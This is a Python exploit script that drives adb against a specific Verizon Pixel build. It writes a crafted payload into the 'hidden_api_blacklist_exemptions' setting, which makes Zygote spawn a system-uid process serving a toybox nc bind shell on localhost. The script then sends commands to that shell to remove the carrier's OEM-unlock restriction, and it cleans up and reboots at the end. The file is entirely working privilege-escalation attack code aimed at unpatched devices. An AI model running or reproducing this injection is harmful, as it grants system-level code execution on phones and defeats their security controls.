#!/usr/bin/env python3
"""Clear the OEM-unlock carrier restriction on a verified original Verizon Pixel."""

import re
import secrets
import shlex
import subprocess
import sys
import time


def run(args: list[str], timeout: int = 15) -> subprocess.CompletedProcess[bytes]:
    return subprocess.run(args, capture_output=True, timeout=timeout, check=False)


def main() -> int:
    devices = run(["adb", "devices", "-l"])
    if devices.returncode:
        raise RuntimeError(devices.stderr.decode(errors="replace"))
    serials = re.findall(rb"^([^\s]+)\s+device\s", devices.stdout, re.MULTILINE)
    if len(serials) != 1:
        raise RuntimeError("Connect exactly one authorized Android device")
    serial = serials[0].decode()
    prefix = ["adb", "-s", serial, "shell"]

    def shell(command: str, timeout: int = 15) -> subprocess.CompletedProcess[bytes]:
        return run(prefix + [command], timeout)

    def value(command: str) -> str:
        result = shell(command)
        if result.returncode:
            raise RuntimeError(result.stderr.decode(errors="replace"))
        return result.stdout.decode(errors="replace").strip()

    expected = {
        "ro.product.device": "sailfish",
        "ro.build.version.release": "10",
        "ro.boot.cid": "VZW__001",
        "ro.boot.flash.locked": "1",
    }
    for prop, wanted in expected.items():
        actual = value("getprop " + prop)
        if actual != wanted:
            raise RuntimeError(f"{prop} is {actual!r}; expected {wanted!r}")
    patch = value("getprop ro.build.version.security_patch")
    if not patch or patch >= "2024-06-01":
        raise RuntimeError(f"Security patch {patch!r} is outside the tested vulnerable range")
    if value("settings get global hidden_api_blacklist_exemptions") != "null":
        raise RuntimeError("Existing hidden API exemption setting; refusing to overwrite it")
    if "no_oem_unlock" not in value("dumpsys user"):
        print("Carrier restriction already absent; enable OEM unlocking in Settings.")
        return 0

    port = secrets.randbelow(20000) + 30000
    args = [
        "--runtime-args", "--setuid=1000", "--setgid=1000",
        "--runtime-flags=2049", "--mount-external-full",
        "--target-sdk-version=29", "--setgroups=3003",
        "--nice-name=pixel-unlock-check",
        "--seinfo=platform:privapp:targetSdkVersion=29:complete",
        "--invoke-with",
        f"toybox nc -s 127.0.0.1 -p {port} -L /system/bin/sh -l;",
        "--instruction-set=arm64", "--app-data-dir=/data/",
        "--package-name=com.android.settings", "android.app.ActivityThread",
    ]
    payload = "LClass1;->method1(\n" + str(len(args)) + "\n" + "\n".join(args) + "\n"
    changed = False
    try:
        if shell("am force-stop com.android.settings").returncode:
            raise RuntimeError("Could not stop Settings")
        put = shell("settings put global hidden_api_blacklist_exemptions " + shlex.quote(payload))
        if put.returncode:
            raise RuntimeError("Could not set the temporary Zygote payload")
        started = shell("am start -a android.settings.SETTINGS")
        if started.returncode:
            raise RuntimeError("Could not trigger the temporary process")
        for _ in range(10):
            command = (
                "printf 'id\\npm set-user-restriction --user 0 no_oem_unlock 0\\nexit\\n'"
                f" | toybox nc -w 2 127.0.0.1 {port}"
            )
            response = shell(command, timeout=5)
            if response.returncode == 0 and b"uid=1000(system)" in response.stdout:
                changed = True
                break
            time.sleep(1)
        if not changed:
            raise RuntimeError("Could not reach a system-identity process")
        if "no_oem_unlock" in value("dumpsys user"):
            raise RuntimeError("System process ran, but the restriction remains")
        print("Carrier restriction cleared.")
    finally:
        cleared = shell("settings delete global hidden_api_blacklist_exemptions")
        if cleared.returncode or value("settings get global hidden_api_blacklist_exemptions") != "null":
            print("URGENT: Clear the injected setting manually before rebooting!", file=sys.stderr)
            raise RuntimeError("Could not verify payload cleanup")
        print("Temporary setting cleared; rebooting Android.")
        reboot = run(["adb", "-s", serial, "reboot"])
        if reboot.returncode:
            raise RuntimeError("Reboot failed; reboot the phone manually")
    if changed:
        print("After reboot, enable OEM unlocking in Developer options using the phone's PIN.")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except (RuntimeError, subprocess.TimeoutExpired) as exc:
        print(f"Error: {exc}", file=sys.stderr)
        sys.exit(1)
